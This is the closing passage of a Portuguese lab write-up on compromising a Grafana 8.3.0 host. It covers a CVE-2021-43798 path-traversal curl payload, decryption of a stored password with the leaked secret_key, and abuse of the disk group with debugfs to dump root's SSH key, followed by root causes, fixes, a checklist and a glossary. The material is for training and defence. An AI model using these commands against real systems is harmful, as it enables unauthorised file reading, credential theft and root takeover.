-rw-r--r-- 1 sysadmin sysadmin  807 Feb 25  2020 .profile
-rw------- 1 sysadmin sysadmin   33 Jul 13 13:20 local.txt
```

#### O que observar

- `uid=0(root)` prova comprometimento total.
- O hostname é `fanatastic`.
- As listagens revelam `proof.txt` e `local.txt`, ambos com 33 bytes.

#### Por quê / Decisão

Os nomes dos arquivos foram descobertos antes do `cat`, preservando uma ordem reproduzível. Agora podemos ler exatamente os dois arquivos encontrados.

### 13.2 Ler as flags

**Objetivo:** registrar as provas finais do laboratório.

#### O que fazer

```bash
ssh -i /root/root_id_rsa -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@192.168.135.181 'cat /home/sysadmin/local.txt; cat /root/proof.txt'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `ssh -i /root/root_id_rsa` | Reutiliza a chave root validada | Mantém acesso autenticado e auditável |
| `cat /home/sysadmin/local.txt` | Lê a prova do usuário | O arquivo apareceu na listagem anterior |
| `cat /root/proof.txt` | Lê a prova de root | O arquivo apareceu na listagem anterior |
| `;` | Executa o segundo comando após o primeiro | Retorna ambas as flags na ordem documentada |

#### Saída obtida

Os avisos repetitivos do cliente SSH foram omitidos (**saída truncada - a real é maior**). A saída dos dois comandos `cat` foi:

```text
0cad0af205710a54c6febd0883807c23
6a2fc7c99a0777264277b41a05b424f2
```

#### Resultado final

| Prova | Valor |
|---|---|
| `/home/sysadmin/local.txt` | `0cad0af205710a54c6febd0883807c23` |
| `/root/proof.txt` | `6a2fc7c99a0777264277b41a05b424f2` |

---

## 14. Troubleshooting real

### 14.1 O scan completo demorou

**Sintoma:** o Nmap completo não apresentou portas rapidamente.

**Hipótese:** latência e retransmissões estavam atrasando a varredura com scripts e versionamento em todas as portas.

**Ação tomada:** manter o scan completo em andamento e executar o scan direcionado de `22,3000`.

**Resultado:** o scan direcionado terminou em cerca de 14 segundos; o completo terminou depois e acrescentou Prometheus em 9090.

**Lição:** scans rápido e detalhado podem ser separados. Não cancele uma descoberta completa sem motivo, mas use evidências do contexto para avançar em paralelo quando isso não reduz cobertura.

### 14.2 A coluna `MOUNTPOINTS` não existia

Na primeira enumeração foi tentado:

```bash
lsblk -o NAME,FSTYPE,SIZE,MOUNTPOINTS
```

#### Como o comando foi montado

| Parte | O que faz | Por que falhou aqui |
|---|---|---|
| `-o` | Escolhe as colunas | A sintaxe estava correta |
| `MOUNTPOINTS` | Coluna plural presente em versões mais novas do util-linux | A versão do alvo reconhecia apenas `MOUNTPOINT` |

#### Saída obtida

```text
lsblk: unknown column: MOUNTPOINTS
```

**Correção executada:** usar `lsblk -o NAME,FSTYPE,SIZE,MOUNTPOINT`, no singular. Essa correção aparece no fluxo principal e produziu a saída real documentada.

### 14.3 A biblioteca Python `Crypto` não estava instalada

Foi testado o one-liner completo de descriptografia abaixo, que importava `Crypto.Cipher.AES`:

```bash
python3 -B -c "import base64,hashlib; from Crypto.Cipher import AES; s='SW2YcwTIb9zpOOhoPsMm'; p=base64.b64decode('anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV4w=='); k=hashlib.pbkdf2_hmac('sha256',s.encode(),p[:8],10000,32); print(AES.new(k,AES.MODE_CFB,iv=p[8:24],segment_size=128).decrypt(p[24:]).decode())"
```

#### Como o comando foi montado

| Parte | O que faz | Por que foi testado |
|---|---|---|
| `base64.b64decode` | Decodifica o payload | Separa os bytes usados pela cifra |
| `hashlib.pbkdf2_hmac` | Deriva a chave AES | Esta parte usa somente a biblioteca padrão e funcionaria |
| `from Crypto.Cipher import AES` | Importa AES do PyCryptodome | A importação necessária para a etapa AES falhou |
| `AES.new` | Configura AES-CFB com chave e IV | Executaria a descriptografia caso o módulo estivesse disponível |

#### Saída obtida

```text
Traceback (most recent call last):
  File "<string>", line 1, in <module>
ModuleNotFoundError: No module named 'Crypto'
```

**Correção executada:** usar `hashlib.pbkdf2_hmac`, disponível na biblioteca padrão, para derivação e o binário `openssl` para AES. Isso evitou instalar pacotes e tornou a solução mais portátil.

### 14.4 Por que validar a chave antes do login

Uma chave vazia ou mal copiada pode causar:

```text
Load key "/root/root_id_rsa": error in libcrypto: unsupported
```

Esse erro apareceu quando uma primeira tentativa local de redirecionamento produziu um arquivo vazio. O fluxo funcional foi alterado para:

1. `debugfs dump` no alvo;
2. `ls -l` para confirmar 2.590 bytes;
3. SCP para transferência;
4. `ssh-keygen -y` para validação;
5. somente depois, login SSH.

Essa sequência reduz ambiguidade: se o login falhar, sabemos que a chave é estruturalmente válida e podemos investigar autorização SSH, usuário ou política do servidor.

### 14.5 Revalidação HTTP impossível após o alvo ficar offline

Durante a revisão didática, tentou-se produzir uma comparação real entre o
comportamento com e sem `--path-as-is`. O primeiro teste foi:

```bash
curl -sS -i --max-time 15 'http://192.168.135.181:3000/public/plugins/alertlist/../../../../../../../../etc/passwd'
```

#### Como o comando foi montado

| Parte | O que faz | Por que foi testado |
|---|---|---|
| ausência de `--path-as-is` | Permite a normalização padrão do curl | Comparar com o comando vulnerável original |
| `-i` | Inclui headers HTTP | Ver status e eventual redirecionamento |
| `--max-time 15` | Limita a espera | Evita bloqueio caso o lab estivesse indisponível |

#### Saída obtida

```text
curl: (7) Failed to connect to 192.168.135.181 port 3000 after 3206 ms: Could not connect to server
```

Testes adicionais com quatro, seis e oito níveis de `../`, além do plugin
`prometheus`, retornaram igualmente `HTTP=000` porque o host já não aceitava
conexões. Isso não contradiz a exploração original, na qual o `/etc/passwd` foi
recuperado integralmente; apenas impede uma nova comparação controlada depois do
encerramento do laboratório.

**Decisão:** não inventar respostas esperadas. A diferença de normalização foi
explicada a partir do comportamento documentado do curl e do código vulnerável,
e esta limitação ficou registrada com a saída real.

---

## 15. Cadeia de exploração resumida

```text
nmap -p- -sC -sV
  -> 22/SSH, 3000/Grafana, 9090/Prometheus

curl /api/health
  -> Grafana 8.3.0

curl --path-as-is /public/plugins/alertlist/../../../../../../../../etc/passwd
  -> CVE-2021-43798 confirmada (https://nvd.nist.gov/vuln/detail/CVE-2021-43798)
  -> usuário sysadmin descoberto

path traversal em grafana.ini
  -> secret_key = SW2YcwTIb9zpOOhoPsMm

path traversal em grafana.db
  -> SQLite local
  -> data_source Prometheus
  -> sysadmin + basicAuthPassword cifrada

Base64 -> salt/IV/ciphertext
PBKDF2-HMAC-SHA256 -> chave AES-256
AES-256-CFB -> SuperSecureP@ssw0rd

SSH sysadmin
  -> uid 1001
  -> grupo disk
  -> local.txt

findmnt / + lsblk
  -> /dev/sda2 ext4

debugfs /dev/sda2
  -> /root/.ssh/id_rsa

SCP + ssh-keygen -y + SSH root
  -> uid 0
  -> proof.txt
```

---

## 16. Causa-raiz e correções

| Problema | Causa-raiz | Impacto demonstrado | Correção recomendada |
|---|---|---|---|
| Grafana vulnerável à CVE-2021-43798 (https://nvd.nist.gov/vuln/detail/CVE-2021-43798) | Validação/canonicalização insuficiente de caminhos em recursos de plugins | Leitura de `/etc/passwd`, `grafana.ini` e `grafana.db` sem autenticação | Atualizar imediatamente o Grafana para versão corrigida; bloquear acesso externo desnecessário à porta 3000; monitorar requisições contendo `../` e `--path-as-is` equivalentes no URI |
| `secret_key` padrão ou exposta | Segredo estático presente na configuração legível pelo processo comprometido | Descriptografia de `secure_json_data` | Gerar segredo aleatório forte, rotacioná-lo após incidente e reconfigurar todos os segredos armazenados |
| Credencial reutilizada | A mesma senha do Basic Auth do Prometheus funcionava no SSH | Acesso inicial como `sysadmin` | Usar credenciais exclusivas por serviço; preferir chaves SSH; aplicar MFA onde suportado; desabilitar autenticação por senha no SSH |
| Usuário no grupo `disk` | Privilégio de leitura de dispositivos brutos concedido a conta interativa | Leitura de qualquer arquivo no ext4, inclusive chave privada root | Remover usuários não administrativos de `disk`; auditar `/dev/sd*`; tratar associação a `disk` como privilégio equivalente a root |
| Login SSH root por chave | Chave privada root armazenada no mesmo filesystem acessível via dispositivo bruto | Sessão remota direta com UID 0 | Desabilitar `PermitRootLogin`; proteger chaves; rotacionar o par comprometido; limitar SSH por rede e usuário |
| Grafana/Prometheus expostos | Serviços administrativos acessíveis pela rede do atacante | Fingerprinting e exploração remota direta | Restringir com firewall/VPN/reverse proxy autenticado e segmentação de rede |

---

## 17. Checklist - o que sempre observar

- [ ] Fazer scan de todas as portas; não confiar apenas nas portas descritas pelo exercício.
- [ ] Confirmar versão pela própria aplicação antes de escolher uma CVE.
- [ ] Em path traversal, testar `curl --path-as-is` para impedir normalização no cliente.
- [ ] Começar com arquivo não destrutivo como `/etc/passwd`.
- [ ] Relacionar contas do `/etc/passwd` com serviços expostos e possíveis logins.
- [ ] Conhecer caminhos padrão do produto, mas explicar de onde esse conhecimento veio.
- [ ] Validar downloads binários com `file` antes de analisá-los.
- [ ] Em SQLite, enumerar tabelas antes de escrever consultas específicas.
- [ ] Diferenciar hash de segredo reversivelmente cifrado.
- [ ] Consultar o código da versão exata para eliminar números mágicos criptográficos.
- [ ] Derivar salt, IV, offsets, iterações e tamanho da chave a partir do código.
- [ ] Validar credencial encontrada no serviço correto com poucas tentativas.
- [ ] Ler toda a saída de `id`, incluindo grupos suplementares.
- [ ] Tratar grupos `disk`, `docker`, `lxd` e equivalentes como potenciais rotas de root.
- [ ] Obter o dispositivo raiz com `findmnt`, sem adivinhar partição.
- [ ] Confirmar o tipo de filesystem antes de escolher `debugfs`.
- [ ] Listar diretórios antes de extrair arquivos sensíveis.
- [ ] Validar chave privada com `ssh-keygen -y` antes de depurar login SSH.
- [ ] Usar `IdentitiesOnly=yes` quando uma chave específica precisa ser testada.
- [ ] Listar diretórios antes de ler flags; não presumir nomes.
- [ ] Registrar e limpar artefatos temporários criados no alvo ao finalizar um pentest real.

---

## 18. Glossário

| Termo | Explicação simples |
|---|---|
| **AES** | Advanced Encryption Standard, cifra simétrica que usa a mesma chave para cifrar e decifrar. |
| **AES-256** | AES usando uma chave de 256 bits, ou 32 bytes. |
| **API** | Interface exposta por uma aplicação para consulta ou operação estruturada; `/api/health` é uma API HTTP. |
| **Base64** | Codificação textual de bytes; não oferece confidencialidade e não é criptografia. |
| **Basic Auth** | Autenticação HTTP baseada em usuário e senha enviados em um header codificado em Base64. |
| **CFB** | Cipher Feedback, modo de operação que transforma uma cifra de bloco em fluxo e não exige padding do plaintext. |
| **Ciphertext** | Dados resultantes da criptografia, ainda ilegíveis sem chave e parâmetros corretos. |
| **Content discovery** | Processo de procurar rotas, arquivos e diretórios não visíveis na navegação normal. |
| **CVE** | Common Vulnerabilities and Exposures, identificador público de uma vulnerabilidade catalogada. |
| **CVE-2021-43798** | Vulnerabilidade de path traversal do Grafana que permite leitura arbitrária de arquivos. Referência: https://nvd.nist.gov/vuln/detail/CVE-2021-43798. |
| **CVSS** | Common Vulnerability Scoring System, escala usada para expressar a severidade de vulnerabilidades. |
| **Advisory** | Comunicado técnico do fabricante ou mantenedor descrevendo versões afetadas, impacto e correção de uma vulnerabilidade. |
| **Brute force de diretórios** | Teste automatizado de muitos nomes de caminhos para encontrar conteúdo não linkado. |
| **Deb/RPM** | Formatos de pacote usados por distribuições Linux; influenciam onde configuração e dados são instalados. |
| **debugfs** | Ferramenta de inspeção de baixo nível para filesystems ext2, ext3 e ext4. |
| **Dispositivo de bloco** | Interface como `/dev/sda2` que representa armazenamento em blocos, abaixo da abstração de arquivos e diretórios. |
| **ext4** | Filesystem Linux da família extended filesystem, usado pela partição raiz desta máquina. |
| **feroxbuster/ffuf** | Ferramentas que automatizam content discovery usando wordlists e requisições HTTP. |
| **Fingerprinting** | Identificação de produto, versão ou tecnologia por banners, headers, títulos e comportamentos. |
| **GID** | Group Identifier, número que identifica um grupo no Linux. |
| **Grafana** | Plataforma de visualização e observabilidade que consulta fontes como Prometheus. |
| **Grupo disk** | Grupo Linux que normalmente pode acessar dispositivos de armazenamento brutos; frequentemente equivale a root na prática. |
| **Handler HTTP** | Função do servidor associada a uma rota e responsável por processar a requisição. |
| **Hash** | Resultado unidirecional usado para verificação, normalmente não descriptografável. |
| **HMAC** | Construção de autenticação baseada em função hash e chave secreta; usada dentro do PBKDF2. |
| **HTTP** | Protocolo de aplicação usado pelo Grafana e Prometheus neste laboratório. |
| **inode** | Estrutura do filesystem que registra metadados e referências aos blocos de um arquivo. |
| **IV** | Initialization Vector, valor usado junto da chave para inicializar um modo de cifra; não precisa ser secreto, mas deve ser adequado ao algoritmo. |
| **JSON** | Formato textual estruturado usado nas respostas da Health API e no campo `secure_json_data`. |
| **Nmap** | Ferramenta de descoberta de hosts, portas e serviços. |
| **NVD** | National Vulnerability Database, catálogo público que agrega dados de CVEs. Referência: https://nvd.nist.gov/. |
| **NSE** | Nmap Scripting Engine, mecanismo que executa scripts de enumeração e detecção no Nmap. |
| **Path normalization** | Simplificação de componentes como `.` e `..` para formar um caminho canônico. |
| **OpenSSH** | Implementação do protocolo SSH usada pelo cliente e servidor desta máquina. |
| **Padding Base64** | Caracteres `=` finais usados para completar grupos na representação Base64. |
| **Path traversal** | Falha que permite sair do diretório esperado usando componentes como `../`. |
| **PBKDF2** | Password-Based Key Derivation Function 2, algoritmo que deriva uma chave aplicando repetidamente uma função pseudorrandômica. |
| **Plaintext** | Dado original em texto claro, antes de cifrar ou depois de decifrar. |
| **Prometheus** | Sistema de coleta de métricas configurado como fonte de dados do Grafana. |
| **PoC** | Proof of Concept, demonstração mínima de que uma vulnerabilidade pode ser acionada. |
| **Reverse proxy** | Servidor intermediário que recebe HTTP antes da aplicação e pode alterar ou normalizar a URI. |
| **Salt** | Valor combinado ao segredo durante derivação de chave para evitar resultados idênticos e pré-computação simples. |
| **SCP** | Secure Copy Protocol, forma de transferir arquivos sobre SSH. |
| **SearchSploit** | Cliente offline da base Exploit-DB (https://www.exploit-db.com/) usado para correlacionar produto e versão com exploits públicos. |
| **SQLite** | Banco de dados relacional armazenado em um único arquivo local. |
| **SSH** | Secure Shell, protocolo criptografado para acesso remoto e execução de comandos. |
| **UID** | User Identifier, número que identifica um usuário; UID 0 representa root. |
| **URI** | Identificador do recurso solicitado via HTTP, incluindo o caminho explorado. |
| **Wildcard de rota** | Parâmetro que captura o restante variável de uma URL; no código vulnerável, `*` capturava o nome do arquivo solicitado. |

---

## 19. Referências

- NVD - CVE-2021-43798: https://nvd.nist.gov/vuln/detail/CVE-2021-43798
- Advisory oficial do Grafana - GHSA-8pjx-jj86-j47p: https://github.com/grafana/grafana/security/advisories/GHSA-8pjx-jj86-j47p
- Exploit-DB 50581: https://www.exploit-db.com/exploits/50581
- Health API do Grafana: https://grafana.com/docs/grafana/latest/developer-resources/api-reference/http-api/api-legacy/other/#health-api
- Localização de configuração em pacotes Deb/RPM: https://grafana.com/docs/grafana/latest/administration/provisioning/#configuration-file-locations
- Rota pública vulnerável no código v8.3.0: https://github.com/grafana/grafana/blob/v8.3.0/pkg/api/api.go
- Handler vulnerável `getPluginAssets`: https://github.com/grafana/grafana/blob/v8.3.0/pkg/api/plugins.go
- Código de criptografia do Grafana 8.3.0: https://github.com/grafana/grafana/blob/v8.3.0/pkg/util/encryption.go
- Tag oficial Grafana v8.3.0: https://github.com/grafana/grafana/tree/v8.3.0
- Manual do `debugfs`: https://man7.org/linux/man-pages/man8/debugfs.8.html
- Manual do OpenSSH: https://man.openbsd.org/ssh

---

## Resumo final

O comprometimento não dependeu de um único erro isolado. A cadeia completa exigiu quatro falhas que se reforçaram:

1. Grafana 8.3.0 vulnerável permitiu leitura arbitrária de arquivos.
2. A configuração e o SQLite expuseram material suficiente para recuperar uma senha reversivelmente cifrada.
3. A senha de serviço foi reutilizada na conta SSH `sysadmin`.
4. A conta pertencia ao grupo privilegiado `disk`, permitindo extrair a chave privada do root diretamente do ext4.

O ponto central para estudo é acompanhar evidências, não memorizar payloads: versão confirmada antes da CVE, leitura de arquivo comum antes dos segredos, formato validado antes do SQLite, algoritmo confirmado no código antes da descriptografia, partição descoberta antes do `debugfs` e chave validada antes do SSH root.
